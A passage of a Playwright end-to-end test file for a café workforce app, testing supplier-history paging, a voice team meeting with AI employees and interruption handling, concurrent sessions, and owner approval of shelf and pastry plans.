  await expect(earlier).toHaveCount(0);
  expect((await reads()).some(entry => entry.descending && entry.after)).toBe(true);
  await capture(page, "paged-supplier-history", testInfo);
  if (desktop(testInfo)) {
    await expect.poll(async () => (await (await request.get(history + "?activity&id=" + id)).json()).observers).toBe(0);
    await composer.fill("Keep my draft through repair");
    const requests = [];
    const observe = r => {
      const url = new URL(r.url());
      if (url.pathname.endsWith("/events") || url.searchParams.has("limit")) requests.push(r.url());
    };
    page.on("request", observe);
    const beforeWake = (await reads()).length;
    for (const type of ["visibilitychange", "online"]) {
      const probe = page.waitForResponse(r => r.url().endsWith("?activity"));
      await page.evaluate(t => (t === "online" ? window : document).dispatchEvent(new Event(t)), type);
      expect((await probe).ok()).toBeTruthy();
    }
    await page.evaluate(() => new Promise(done => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
    page.off("request", observe);
    expect(requests).toEqual([]);
    expect((await reads()).length).toBe(beforeWake);
    await expect(oldest).toHaveCount(1);
    await expect(composer).toHaveValue("Keep my draft through repair");
    const held = await holdNextRequest(page, "**/api/managed-conversations", r => r.method() === "GET");
    try {
      const result = await request.post(history, { data: { id, completedWhileAway: true } });
      expect(await result.json()).toEqual([204, 204]);
      // Lose the socket notification and stall the entire workspace refresh.
      // The selected view must wake on the revision and retain its expanded window.
      await held.started;
      await expect(page.getByText("Supplier confirmed Saturday delivery.", { exact: true })).toHaveCount(1, { timeout: 10_000 });
      await expect(oldest).toHaveCount(1);
      await expect(answer).toHaveCount(1);
      await expect(composer).toHaveValue("Keep my draft through repair");
    } finally {
      held.release();
      await held.unroute();
    }
    // No webhook, no revision change. Advance only the browser's verification
    // age. Metadata must notice the new activity and restore the loaded prefix.
    await expect.poll(async () => (await (await request.get(history + "?activity&id=" + id)).json()).observers).toBe(0);
    const missed = await request.post(history, { data: { id, completedWhileAway: true, lostDelivery: true } });
    expect(missed.status()).toBe(204);
    const verified = page.waitForRequest(r => !!r.headers()["x-aicafe-verify"]);
    await page.evaluate(() => {
      const now = Date.now.bind(Date);
      Date.now = () => now() + 125_000;
      document.dispatchEvent(new Event("visibilitychange"));
    });
    await verified;
    await expect(page.getByText("Supplier moved delivery to Sunday.", { exact: true })).toHaveCount(1, { timeout: 10_000 });
    await expect(oldest).toHaveCount(1);
    await expect(composer).toHaveValue("Keep my draft through repair");
    // Test the browser's offline and online transitions independently of the
    // time-based check. Recover once without dispatching the draft.
    const sent = [];
    page.on("request", r => { if (r.method() === "POST" && r.url().endsWith("/" + id)) sent.push(r); });
    const restored = page.waitForResponse(r => r.url().endsWith("/" + id + "/events"));
    await page.evaluate(() => {
      window.dispatchEvent(new Event("offline"));
      window.dispatchEvent(new Event("online"));
    });
    expect((await restored).ok()).toBeTruthy();
    await expect(composer).toHaveValue("Keep my draft through repair");
    expect(sent).toHaveLength(0);

  }
});

test("team meeting uses ordinary employee chats and stops interrupted speech", async ({ page }, testInfo) => {
  test.setTimeout(150_000);
  // Real Silero and Web Audio. Play a local synthetic "Stop" (FFmpeg
  // flite voice slt) into the mic. No fake speech_started/stopped events.
  await page.addInitScript(sample => {
    // WebKit can collect the mediaDevices wrapper between page load and Join.
    // Retain the wrapper with our synthetic microphone for the whole journey.
    Object.defineProperty(navigator, "mediaDevices", { value: navigator.mediaDevices });
    Object.defineProperty(navigator.mediaDevices, "getUserMedia", { value: async () => {
      const context = new AudioContext();
      const destination = context.createMediaStreamDestination();
      const clip = await context.decodeAudioData(Uint8Array.from(atob(sample), c => c.charCodeAt(0)).buffer);
      window.speak = () => {
        const source = context.createBufferSource();
        source.buffer = clip;
        source.connect(destination);
        source.start();
      };
      window.meetingTrack = destination.stream.getAudioTracks()[0];
      return destination.stream;
    } });
    const stop = AudioBufferSourceNode.prototype.stop;
    window.stops = 0;
    AudioBufferSourceNode.prototype.stop = function(...args) { window.stops++; return stop.apply(this, args); };
  }, fs.readFileSync(path.join(__dirname, "meeting-stop.mp3")).toString("base64"));
  let commits = 0, references = 0;
  const choices = [], preparations = [];
  let team, socket, frames = 0, created = 0, steered = 0, target = 0;
  const spoken = [], submissions = [];
  const clocks = [], closed = [];
  let shortCall = false;
  await page.route("**/api/workforce", async route => {
    const response = await route.fetch();
    team = (await response.json()).employees.filter(e => e.state === "active");
    await route.fulfill({ response });
  });
  await page.route("**/api/workspace/meeting", async route => {
    const input = route.request().postDataJSON();
    if (["usage", "join", "renew", "leave"].includes(input.operation)) {
      const response = await route.fetch();
      const time = await response.json();
      clocks.push({ ...time, operation: input.operation });
      if (shortCall && input.operation === "join") {
        time.remaining_ms = time.lease_ms = 3000;
      }
      return route.fulfill({ response, json: time });
    }
    expect(input.call).toBe(clocks.filter(c => c.operation === "join").at(-1).call);
    if (input.operation === "listen") return route.fulfill({ json: { value: "test", participants: team } });
    if (input.operation === "turn") {
      const events = input.text === "Any spare boards?" ? [
        { type: "speech", id: "meeting", text: "In the copper cabinet.", complete: true },
        { type: "done" },
      ] : [{ type: "managed" }];
      return route.fulfill({ contentType: "text/event-stream", body: events.map(e => "data: " + JSON.stringify(e) + "\n\n").join("") });
    }
    if (input.operation === "prepare") {
      expect(input).toEqual({ operation: "prepare", employee: team[target].id, call: input.call });
      preparations.push(input.employee);
      return route.continue();
    }
    if (input.operation === "floor") {
      choices.push(input.text);
      const floor = input.text === "No reply needed" ? "quiet" : input.text === "Unclear name" ? "clarify" : input.text === "About" ? "hold" : team[target].id;
      const prior = input.contributions.filter(c => c.speaker !== floor);
      if (input.contributions.length > 1) references++;
      if (target === 1) expect(JSON.stringify(prior)).not.toContain("cold brew");
      return route.fulfill({ json: { floor, participants: team, reference: prior.at(-1)?.speaker ?? null } });
    }
    spoken.push(input);
    // These fixtures must still be playing after screenshots and button
    // taps, so both barge-in and confirmed End stop a live buffer.
    const interruptible = input.text.includes("cold brew") || input.text.includes("nothing else to add today");
    const seconds = target === 0 && interruptible ? 12 : 3;
    return route.fulfill({ body: Buffer.alloc(44100 * seconds), contentType: "application/octet-stream" });
  });
  await page.routeWebSocket("wss://api.dotwave.ai/**", ws => {
    socket = ws;
    ws.onClose(() => closed.push(ws));
    ws.onMessage(raw => {
      const { type } = JSON.parse(raw);
      if (type === "input_audio_buffer.append") frames++;
      if (type === "input_audio_buffer.commit") commits++;
    });
  });
  page.on("request", request => {
    if (request.method() !== "POST") return;
    if (request.url().endsWith("/conversations")) { created++; submissions.push(request.postDataJSON().input[0].text); }
    if (/managed-conversations\/[^/]+$/.test(request.url())) steered++;
  });
  await signIn(page);
  await page.getByRole("button", { name: "Team meeting" }).click();
  const dialog = page.getByRole("dialog");
  await expect(dialog.getByRole("listitem")).toHaveCount(team.length + 1);
  await expect(dialog).toContainText("left today");
  await capture(page, "team-lobby", testInfo);
  await dialog.getByText("Join call").click();
  await expect.poll(() => frames).toBeGreaterThan(0);
  await dialog.getByText("Mute", { exact: true }).click();
  expect(await page.evaluate(() => window.meetingTrack.enabled)).toBe(false);
  const complete = (item_id, transcript) => {
    const event = JSON.stringify({ type: "conversation.item.input_audio_transcription.completed", item_id, transcript });
    socket.send(event);
    socket.send(event);
  };
  complete("muted", "Ignore me");
  await dialog.getByText("Unmute").click();
  const current = dialog.locator('li[aria-current="true"]');
  let turns = 0;
  const start = async () => {
    await page.evaluate(() => window.speak());
    await expect(current).toContainText("You");
  };
  const committed = async item_id => {
    const count = ++turns;
    await expect.poll(() => commits).toBe(count);
    socket.send(JSON.stringify({ type: "input_audio_buffer.committed", item_id }));
  };
  const say = async (id, text) => {
    await start();
    await committed(id);
    complete(id, text);
  };
  await say("uncertain", "Unclear name");
  await expect(dialog.getByRole("alert")).toContainText("Who did you mean?");
  expect([created, steered, spoken.length]).toEqual([0, 0, 0]);
  // A Silero pause can arrive when only a fragment is visible. Dictation
  // must keep moving without spending the one early read on that fragment.
  await start();
  socket.send(JSON.stringify({ type: "conversation.item.input_audio_transcription.delta", item_id: "a", delta: "Ab" }));
  await expect(dialog.getByRole("region", { name: "Live captions" })).toContainText("Ab");
  await committed("a");
  complete("a", "About");
  await expect.poll(() => choices).toContain("About");
  expect(choices).not.toContain("Ab");
  await expect(dialog.getByRole("alert")).toHaveCount(0);
  await expect(dialog).toContainText("About");
  await start();
  socket.send(JSON.stringify({ type: "conversation.item.input_audio_transcription.delta", item_id: "b", delta: "Satur" }));
  await expect(dialog).toContainText("About Satur");
  await capture(page, "team-owner", testInfo);
  await dialog.getByRole("button", { name: "Transcript" }).click();
  await expect(dialog.getByRole("log")).toContainText("About Satur");
  await expect.poll(() => choices).toContain("About Satur");
  await expect.poll(() => preparations).toContain(team[0].id);
  expect([created, steered, spoken.length]).toEqual([0, 0, 0]);
  await dialog.getByRole("button", { name: "Transcript" }).click();
  await committed("b");
  complete("b", "Saturday");
  await expect(dialog).toContainText("About Saturday");
  await expect.poll(() => spoken.length, { timeout: 15000 }).toBeGreaterThan(0);
  expect(spoken[0].employee).toBe(team[0].id);
  await expect.poll(() => spoken.map(part => part.text).join(" ")).toContain("rush is covered");
  expect(spoken.some(part => part.text.includes("Fabricated success"))).toBe(false);
  await expect(current).toContainText(team[0].name);
  const captions = dialog.getByRole("region", { name: "Live captions" });
  await expect(captions).toContainText("Mostly.");
  await expect(captions).not.toContainText("rush is covered");
  await expect(captions).toContainText("rush is covered");
  await expect(captions).not.toContainText("**");
  await capture(page, "team-meeting", testInfo);
  await dialog.getByRole("button", { name: "Transcript" }).click();
  await expect(dialog.getByRole("log")).toContainText("About Saturday");
  await expect(dialog.getByRole("log")).toContainText("Mostly.");
  await capture(page, "team-transcript", testInfo);
  await dialog.getByRole("button", { name: "Transcript" }).click();
  await dialog.getByRole("button", { name: "Live captions" }).click();
  await expect(captions).toHaveCount(0);
  await dialog.getByRole("button", { name: "Live captions" }).click();
  await noHorizontalScroll(page);
  await expect(dialog.getByText("Skip next quote")).toBeVisible();
  let releaseRead, holding = false;
  let gate = new Promise(resolve => { releaseRead = resolve; });
  const delayed = team.length - 2;
  // A new chat's first answer comes back on the request that started it.
  await page.route("**/api/workforce/*/conversations", async route => {
    if (target !== delayed || holding) return route.continue();
    holding = true;
    const response = await route.fetch();
    await gate;
    // The page may have ended the meeting by then.
    await route.fulfill({ response }).catch(() => undefined);
  });
  for (target = 1; target < team.length; target++) {
    if (target === 2) await dialog.getByText("Skip next quote").click();
    await start();
    if (target === 1) {
      // Barge-in stops real queued buffers before ASR returns any text.
      await expect.poll(() => page.evaluate(() => window.stops)).toBeGreaterThan(0);
    }
    await committed(String(target));
    complete(String(target), team[target].name + ", is Saturday covered?");
    if (target === delayed) {
      await expect.poll(() => holding).toBe(true);
      await expect(dialog.getByRole("listitem").filter({ hasText: team[target].name })).toContainText("Working");
      continue;
    }
    await expect.poll(() => spoken.some(part => part.employee === team[target].id), { timeout: 15000 }).toBe(true);
    await expect(current).toContainText(team[target].name);
    if (target === 1) {
      await expect.poll(() => page.evaluate(() => window.stops)).toBeGreaterThan(0);
      await expect(captions).not.toContainText("cold brew");
      await expect(captions).toContainText("rush is covered");
    }
  }
  // The other employee can answer with the first one's work pending.
  // Deliver the held response during their speech. It must wait its turn.
  await capture(page, "team-working", testInfo);
  releaseRead();
  await expect(current).toContainText(team.at(-1).name);
  await expect(current).toContainText(team[delayed].name, { timeout: 25000 });
  await expect(current).toHaveCount(1);
  expect(spoken.filter(s => s.employee === team[delayed].id && s.text === "Mostly.")).toHaveLength(1);
  expect(submissions[0]).toBe("About Saturday");
  await dialog.getByRole("button", { name: "Transcript" }).click();
  await expect(dialog.getByRole("log")).toContainText("Interrupted mid-phrase");
  await dialog.getByRole("button", { name: "Transcript" }).click();
  expect(submissions[1]).toContain("> " + team[0].name + " — Mostly.");
  expect(submissions[1]).not.toContain("cold brew");
  expect(submissions[2]).not.toContain("Mostly.");
  expect(submissions[3]).toContain("> " + team[1].name + " — Mostly.");
  expect(references).toBeGreaterThanOrEqual(2);
  expect(submissions.join(" ")).not.toContain("Fabricated success");
  const originalSocket = socket;
  await socket.close();
  await expect.poll(() => socket !== originalSocket).toBe(true);
  await expect(dialog.getByText("Mute", { exact: true })).toBeEnabled();
  target = 0;
  await start();
  const reads = [], sent = [];
  const track = request => {
    if (!request.url().includes("/api/managed-conversations/")) return;
    if (request.method() === "POST") sent.push(request);
    // The workspace can independently refresh its catalog after a submission.
    else if (request.url().endsWith("/events") || !steered) reads.push(request.url());
  };
  page.on("request", track);
  socket.send(JSON.stringify({ type: "conversation.item.input_audio_transcription.delta", item_id: "c", delta: "What about next" }));
  await committed("c");
  expect(steered).toBe(0);
  complete("c", "What about next month?");
  await expect.poll(() => page.evaluate(() => window.stops)).toBeGreaterThan(0);
  await expect(dialog).toContainText("I'll post what I find here", { timeout: 15000 });
  page.off("request", track);
  // The follow-up's own request brought the answer: nothing was read before it and nothing else listened.
  expect(sent.map(request => request.headers()["x-aicafe-stream"])).toEqual(["sending"]);
  expect(reads.filter(url => url.endsWith("/events") || url === sent[0].url())).toEqual([]);
  await dialog.getByRole("button", { name: "Stop playback" }).click();
  await expect(current).toHaveCount(0);
  await expect.poll(() => clocks.some(c => c.operation === "renew")).toBe(true);
  const confirm = page.getByRole("alertdialog", { name: "End the meeting for everyone?" });
  const end = dialog.getByRole("button", { name: "End", exact: true });
  await end.click();
  const stay = confirm.getByRole("button", { name: "Stay in meeting" });
  await expect(stay).toBeFocused();
  await expect(confirm).toContainText("the team will stop talking");
  await capture(page, "team-end", testInfo);
  await stay.click();
  await expect(end).toBeFocused();
  await page.keyboard.press("Escape");
  await expect(stay).toBeFocused();
  await stay.press("Escape");
  await expect(confirm).toHaveCount(0);
  if (desktop(testInfo)) {
    await expect(end).toBeFocused();
    await page.locator(".scrim:visible").click({ position: { x: 12, y: 12 } });
    await expect(confirm).toBeVisible();
    await stay.click();
  }
  expect(await page.evaluate(() => window.meetingTrack.readyState)).toBe("live");
  expect(clocks.filter(c => c.operation === "leave")).toHaveLength(0);
  const beforeStay = frames;
  await expect.poll(() => frames).toBeGreaterThan(beforeStay);
  await dialog.getByText("End and open chat").click();
  await confirm.getByText("End and open chat").click();
  await expect(page.locator("main")).toContainText("What about next month?", { timeout: 15000 });
  expect(await page.evaluate(() => window.meetingTrack.readyState)).toBe("ended");
  await page.reload();
  await expect(page.locator("main")).toContainText("About Saturday", { timeout: 15000 });
  expect([created, steered]).toEqual([team.length, 1]);
  const composer = page.locator(".aui-composer-root textarea");
  await composer.fill("Check again on Saturday");
  await composer.press("Enter");
  await expect.poll(() => steered).toBe(2);
  await expect(page.locator("main")).toContainText("Check again on Saturday");
  await page.getByRole("button", { name: "Team meeting" }).click();
  await dialog.getByText("Join call").click();
  await expect(dialog.getByText("Mute", { exact: true })).toBeEnabled();
  // The last part finalizes first. No reply may interrupt a still-open phrase.
  for (const id of ["start", "end"]) {
    await start();
    if (id === "end") await dialog.getByText("Finish speaking").click();
    await committed(id);
  }
  socket.send(JSON.stringify({ type: "conversation.item.input_audio_transcription.completed", item_id: "end", transcript: "for today?" }));
  await expect(captions).toContainText("for today?");
  expect(steered).toBe(2);
  socket.send(JSON.stringify({ type: "conversation.item.input_audio_transcription.completed", item_id: "start", transcript: "Anything else" }));
  await expect.poll(() => steered).toBe(3);
  await expect(captions).toContainText("nothing else to add today", { timeout: 15000 });
  await expect(current).toContainText(team[0].name);
  await capture(page, "team-wrap-up", testInfo);
  const lastSocket = socket;
  const stops = await page.evaluate(() => window.stops);
  await end.click();
  await confirm.getByRole("button", { name: "End meeting" }).click();
  await expect.poll(() => closed.includes(lastSocket)).toBe(true);
  expect(await page.evaluate(() => window.stops)).toBeGreaterThan(stops);
  await expect.poll(() => clocks.filter(c => c.operation === "leave").length).toBe(2);
  const joins = clocks.filter(c => c.operation === "join");
  expect(joins[1].remaining_ms).toBeLessThan(joins[0].remaining_ms);
  await expect(page.locator("main")).toContainText("Anything else for today?", { timeout: 15000 });
  // Silence cancels even an answer that has not yet reached playback.
  target = delayed;
  holding = false;
  gate = new Promise(resolve => { releaseRead = resolve; });

  await page.getByRole("button", { name: "Team meeting" }).click();
  await dialog.getByText("Join call").click();
  await expect(dialog.getByText("Mute", { exact: true })).toBeEnabled();
  await say("mini", "Any spare boards?");
  await expect(captions).toContainText("In the copper cabinet.");
  expect(steered).toBe(3);
  expect(created).toBe(team.length);
  const afterMini = spoken.length;
  await say("waiting", "Check the schedule");
  await expect.poll(() => holding).toBe(true);
  const colleague = dialog.getByRole("listitem").filter({ hasText: team[target].name });
  await expect(colleague).toContainText("Working");
  await say("quiet", "No reply needed");
  await expect(colleague).not.toContainText("Working");
  releaseRead();
  await expect(captions).toContainText("No reply needed");
  await end.click();
  await confirm.getByRole("button", { name: "End meeting" }).click();
  await expect.poll(() => clocks.filter(c => c.operation === "leave").length).toBe(3);
  expect(spoken).toHaveLength(afterMini);
  shortCall = true;
  await page.getByRole("button", { name: "Team meeting" }).click();
  await dialog.getByText("Join call").click();
  await expect(dialog.getByText("Mute", { exact: true })).toBeEnabled();
  await end.click();
  await expect(confirm).toBeVisible();
  await expect(confirm).toHaveCount(0);
  await expect(dialog).toContainText("Today’s meeting time is used up.");
  expect(await page.evaluate(() => window.meetingTrack.readyState)).toBe("ended");
  await expect.poll(() => clocks.filter(c => c.operation === "leave").length).toBe(4);
  expect(steered).toBe(3);
  expect(created).toBe(team.length + 1);
  expect(commits).toBe(turns);
});

test("eight sessions can open the workspace and send two waves to all five employees", async ({ browser }, testInfo) => {
  test.skip(!desktop(testInfo));
  test.setTimeout(240000);
  const contexts = await Promise.all(Array.from({length: 8}, () => browser.newContext({ viewport:{width:1440,height:900} })));
  const pages = await Promise.all(contexts.map(c => c.newPage()));
  const creations = [], errors = [], ids = new Set();
  for (const page of pages) page.on("response", response => {
    const path = new URL(response.url()).pathname;
    if (response.request().method() === "POST" && /^\/api\/workforce\/[^/]+\/conversations$/.test(path))
      creations.push(response.status());
    if (path === "/api/managed-conversations" && !response.ok()) errors.push(response.status());
  });
  try {
    const writers = pages.slice(0,5);
    const login = async page => {
      await signIn(page);
      await expect(page.locator(".lede")).toContainText(/decision.*need|caught up/, { timeout: 60000 });
    };
    await Promise.all(pages.map(login));
    for (const wave of [1,2]) {
      if (wave === 2) await Promise.all(writers.map(page => page.goto(url() + "/")));
      const inputs = await Promise.all(writers.map(async (page,index) => {
        await page.getByRole("button", { name: /Choose who to ask/ }).click();
        const choice = page.getByRole("menuitemradio").nth(index);
        await choice.click();
        await expect(page.getByRole("menu", {name:"Choose who to ask"})).toBeHidden();
        const input = page.locator(".aui-composer-root textarea");
        const message = "Stock check for shift " + wave + " counter " + index;
        await input.fill(message);
        await expect(input).toHaveValue(message);
        return { page, input, message };
      }));
      const start = Date.now();
      const employees = new Set();
      const switchChats = async () => {
        const list = pages[5].locator(".rail .conv-item");
        for (const index of [0,1,0]) await list.nth(index).click();
      };
      await Promise.all([switchChats(), ...inputs.map(async ({ page, input, message }) => {
        const [created] = await Promise.all([page.waitForResponse(r => r.request().method() === "POST" &&
          /\/api\/workforce\/[^/]+\/conversations$/.test(r.url()), {timeout:60000}), input.press("Enter")]);
        expect(created.status()).toBe(201);
        employees.add(new URL(created.url()).pathname.split("/").at(-2));
        await expect(page.locator('[data-slot="aui_user-message-root"]', {hasText:message})).toHaveCount(1, {timeout:60000});
        await expect(page).toHaveURL(/#thread-/);
        ids.add(new URL(page.url()).hash);
        await expect(page.getByText(/I'll post what I find here/).last()).toBeVisible({timeout:60000});
        await expect(page.getByRole("button", { name:"Stop", exact:true })).toHaveCount(0);
      })]);
      console.log("OWNER_WAVE", { wave, employees: employees.size, unique: ids.size, elapsedMs: Date.now()-start });
      expect(employees.size).toBe(5);
      expect(ids.size).toBe(5*wave);
    }
    expect(creations).toEqual(Array(10).fill(201));
    expect(errors).toEqual([]);
  } finally { await Promise.all(contexts.map(c => c.close())); }
});

// What the server sends about a plan: only the owner's words (src/application/workforce-http.ts).
const shelfPlan = { id: "ce6770c0-6456-4c09-8364-ac851c393c97", revision: 1, employeeId: "assigned", doing: "Put a second pickup shelf by the door",
  problem: "Guests waited 6 minutes for their order last week", goalWords: "Serve orders in at most 4 minutes from Tue, May 12 to Mon, May 18", next: "Message Pat, then check the result at 11:00 AM on Tue, May 19 and tell you how it went",
  material: "shelf sign", goal: { target: 4, unit: "minutes" }, direction: "at_most", who: { name: "Pat", kind: "staff" }, day: "2026-05-12", due: "2026-05-19T18:00:00Z",
  period: { from: "2026-05-12", through: "2026-05-18" }, actions: ["accept", "decline"], state: "Needs your yes", deliveries: [], adoption: "unknown", figure: { value: "4", note: "minutes or less" } };
const planCard = (scope, text) => scope.locator(".decision").filter({ hasText: text });
/** In Work one decision is open at a time; the others are rows that open it. */
const openNeed = async (page, text) => {
  const row = page.locator("section[aria-label='Needs you'] .lrow").filter({ hasText: text });
  await expect(planCard(page, text).or(row).first()).toBeVisible();
  if (await row.count()) await row.click();
};
/** Home shows one decision of the stack, in the order they arrived; Next goes through them. */
const bringUp = async (stack, text) => {
  const total = Number((await stack.locator(".decision-top").textContent()).match(/\d+ of (\d+)/)?.[1] ?? 1);
  for (let i = 0; i < total && !await planCard(stack, text).filter({ visible: true }).count(); i++)
    await stack.getByRole("button", { name: "Next", exact: true }).click();
  return planCard(stack, text);
};

test("Work decides a plan with one tap and an optional note, then asks whether it was done and lets the owner change that", async ({ page }, testInfo) => {
  await signIn(page);
  const plan = shelfPlan, actions = [];
  let shown = plan;
  const found = "Found 3 minutes. Goal: Serve orders in at most 4 minutes.";
  const later = () => {
    const { goal: _goal, material: _material, next, ...accepted } = { ...plan, revision: 2, figure: { value: "3", note: "minutes, goal was 4" }, thread: { name: "Pat" }, note: actions[0].note, actions: ["observed", "unimplemented"] }, said = actions.at(-1).action;
    if (actions.length === 1) return { ...accepted, state: "Was this done?", ask: true, happened: "Pat was asked and hasn't replied yet", result: found };
    return said === "observed" ? { ...accepted, state: "Goal reached", adoption: said, reported: 1, happened: "You said this was done", result: found }
      : { ...accepted, state: "Not done", adoption: said, happened: "You said this wasn't done", result: "The plan wasn't put in place. " + found };
  };
  await page.route("**/cafe-knowledge?brief=1", route => route.fulfill({ json: { plans: actions.length ? [] : [shown], timeZone: "UTC", entries: actions.length ? [later()] : [] } }));
  await page.route("**/cafe-knowledge/decision", route => { actions.push(route.request().postDataJSON()); return route.fulfill({ json: { id: plan.id, revision: 2 } }); });
  await page.goto(url() + "/#work");
  const card = planCard(page, plan.doing).last();
  await openNeed(page, plan.doing);
  for (const text of [plan.doing + "?", plan.problem, "4", "minutes or less", "If you say yes", "Pat", "I need a shelf sign"]) await expect(card).toContainText(text);
  // Nothing about how the app works: no method, source or record words, and nothing to send after a tap.
  await expect(card).not.toContainText(/method|source|revision|proposal|business date/i);
  await expect(card.getByRole("button", { name: "Send note" })).toBeDisabled();
  // Without the sign, one tap writes that for the owner, to send or change.
  await card.getByRole("button", { name: "I need a shelf sign" }).click();
  await expect(card.getByRole("textbox")).toHaveValue("I don’t have a shelf sign. Please design one.");
  await expect(card.getByRole("button", { name: "Send note" })).toBeEnabled();
  await card.getByRole("textbox").fill("");
  await noHorizontalScroll(page);
  await capture(page, "plan-approval", testInfo);
  // Once the sign is made, the plan shows it instead of offering to design one.
  const sign = "3f0c5b1e-6a35-4a53-9d7e-0f3b1c2d4e5f";
  await page.route("**/api/workforce/images/" + sign, route => route.fulfill({ contentType: "image/svg+xml",
    body: '<svg xmlns="http://www.w3.org/2000/svg" width="600" height="900"><rect width="600" height="900" fill="#e8dcc8"/><text x="60" y="450" font-size="80">Pick up here</text></svg>' }));
  const { material: _made, ...withSign } = plan;
  shown = { ...withSign, image: sign };
  await page.reload();
  await openNeed(page, plan.doing);
  await expect.poll(() => card.locator("img").evaluate(image => image.naturalWidth)).toBeGreaterThan(0);
  await expect(card).not.toContainText("I need a");
  // The card in view stays while the café's other decisions load.
  await expect(page.locator("section[aria-label='Needs you'] .decision:visible")).toHaveCount(1);
  await noHorizontalScroll(page);
  await capture(page, "plan-with-sign", testInfo);
  await card.getByRole("textbox").fill("Keep the old shelf too");
  await card.getByRole("button", { name: "Approve", exact: true }).click();
  const entry = page.locator(".review-list details", { hasText: plan.doing }).first(), open = async state => {
    await expect(entry.locator("summary").first()).toContainText(state);
    if (!await entry.evaluate(element => element.open)) await entry.locator("summary").first().click();
  };
  await open("Was this done?");
  for (const text of ["Keep the old shelf too", "Pat was asked and hasn't replied yet", found, "Did Pat do this?"]) await expect(entry).toContainText(text);
  await noHorizontalScroll(page);
  await capture(page, "plan-ask", testInfo);
  await entry.getByRole("button", { name: "Yes, it was done", exact: true }).click();
  await open("Goal reached");
  await expect(entry).toContainText("You said this was done");
  await capture(page, "plan-result", testInfo);
  await entry.getByText("Change this answer").click();
  await entry.getByRole("button", { name: "No", exact: true }).click();
  await open("Not done");
  await expect(entry).toContainText("You said this wasn't done");
  expect(actions).toEqual([{ id: plan.id, revision: 1, action: "accept", note: "Keep the old shelf too" },
    { id: plan.id, revision: 2, action: "observed" }, { id: plan.id, revision: 2, action: "unimplemented", reported: 1 }]);
  await page.unrouteAll({ behavior: "wait" });
});

test("an employee's question shows the saved plan it accepts, whatever words the employee used", async ({ page }, testInfo) => {
  const plan = { ...shelfPlan, id: "7d4a3a0e-5f0e-4a35-9f0c-0e9a4c1f2b6d" };
  await page.route("**/api/managed-conversations", async route => {
    const response = await route.fetch();
    const catalog = await response.json();
    const source = catalog.conversations.find(c => c.kind === "work");
    await route.fulfill({ json: { activity: catalog.activity, questions: [], conversations: [{ ...source, status: "idle",
      ownerActions: { approvals: [], requests: [{ type: "function_call", id: "plan-question", turn_id: "opening", call_id: "plan-question",
        status: "completed", name: "prompt_user", arguments: { title: "Pickup shelf", questions: [{ id: "q", prompt: "Shall we try it?",
          options: [{ id: "yes", label: "Accept", description: "Start on Tuesday", proposal: { id: plan.id, revision: 1 } }] }] } }] } }] } });
  });
  let reads = 0;
  await page.route("**/cafe-knowledge?brief=1&plan=" + plan.id, route => ++reads === 1 ? route.fulfill({ status: 503, json: { error: "Unavailable" } })
    : route.fulfill({ json: { plans: [plan], entries: [], timeZone: "UTC" } }));
  const answers = [];
  await page.route("**/tool-results", route => { answers.push(route.request().postDataJSON());
    return route.fulfill(answers.length === 1 ? { status: 409, json: { error: "This proposal or its evidence has changed." } } : { status: 202 }); });
  await signIn(page);
  const card = page.locator(".deck");
  // Nothing can be accepted before the owner can read the saved plan.
  await expect(card.getByText("The saved plan could not be loaded.")).toBeVisible();
  await expect(card.getByRole("button", { name: "Approve" })).toHaveCount(0);
  await card.getByRole("button", { name: "Retry" }).click();
  for (const text of [plan.doing + "?", plan.problem, "If you say yes"]) await expect(card).toContainText(text);
  // The app's own Approve and Decline, whatever the employee called its choice.
  await expect(card.getByRole("button", { name: /^Accept/ })).toHaveCount(0);
  await noHorizontalScroll(page);
  await capture(page, "plan-question", testInfo);
  await card.getByRole("textbox").fill("From Tuesday");
  await card.getByRole("button", { name: "Approve", exact: true }).click();
  await expect(page.getByText("This proposal or its evidence has changed.").first()).toBeVisible();
  await card.getByRole("button", { name: "Approve", exact: true }).click();
  await expect.poll(() => answers.length).toBe(2);
  expect(answers[1]).toMatchObject({ callId: "plan-question", output: { answers: { q: { optionIds: ["yes"], text: "From Tuesday" } } } });
  await page.unrouteAll({ behavior: "wait" });
});

test("Home shows one plan at a time in full, asks whether a checked one was done, and takes the owner's own goal and dates", async ({ page }, testInfo) => {
  const year = new Date().getFullYear() + 1, { who: _who, ...own } = shelfPlan;
  const plan = { ...shelfPlan, id: "355476bd-9b7e-4c64-93f1-cd2a4e02ae86", revision: 2, of: 1, doing: "Move the display nearer the register", problem: "Only 4 pastries sold last week", goalWords: "Sell at least 7 pastries", figure: { value: "7", note: "pastries or more" },
    goal: { target: 7, unit: "pastries" }, direction: "at_least", period: { from: year + "-04-03", through: year + "-04-09" }, due: year + "-04-10T17:00:00Z" };
  const late = { ...own, id: "355476bd-9b7e-4c64-93f1-cd2a4e02ae87", doing: "Open an hour earlier", state: "Dates have passed", goal: plan.goal, direction: "at_least" };
  const { goal: _goal, material: _material, next: _next, ...checked } = { ...plan, id: "355476bd-9b7e-4c64-93f1-cd2a4e02ae88", problem: "14 samosas were left over last week", figure: { value: "24", note: "samosas, goal was 20" }, thread: { name: "Pat" }, goalWords: "Sell at least 20 samosas", doing: "Put a samosa sign on the counter", actions: ["observed", "unimplemented"], ask: true,
    state: "Was this done?", happened: "Pat was asked and hasn't replied yet", result: "Found 24 samosas. Goal: Sell at least 20 samosas." };
  const reached = { ...checked, id: "355476bd-9b7e-4c64-93f1-cd2a4e02ae89", doing: "Offer a pastry with coffee", ask: false, adoption: "observed", state: "Goal reached", result: "Found 12 pastries. Goal: Sell at least 10 pastries." };
  const actions = [], done = entry => actions.some(action => action.id === entry.id);
  let unread = false;
  await page.route("**/cafe-knowledge?brief=1", route => unread ? route.fulfill({ status: 500, json: { error: "Unavailable" } }) : route.fulfill({ json: { timeZone: "America/Los_Angeles",
    plans: [plan, late].filter(entry => !done(entry)), entries: [done(checked) ? { ...checked, ask: false, state: "Goal reached", adoption: "observed" } : checked, reached] } }));
  await page.route("**/cafe-knowledge/decision", route => { actions.push(route.request().postDataJSON()); return route.fulfill({ json: { id: plan.id, revision: 3 } }); });
  // The app's question about the checked plan is on the owner's account, beside every other question.
  const key = "plan:" + checked.id + "/" + checked.revision;
  await page.route("**/api/managed-conversations", async route => {
    const response = await route.fetch(), catalog = await response.json();
    await route.fulfill({ json: { ...catalog, questions: [...(catalog.questions ?? []), { conversationId: key, callId: key, key, employeeId: "assigned", askedAt: Date.now() - 60_000, reminders: 0 }] } });
  });
  await signIn(page);
  await page.goto(url() + "/#home");
  await expect(page.getByRole("list", { name: "Results" })).toContainText("Found 12 pastries");
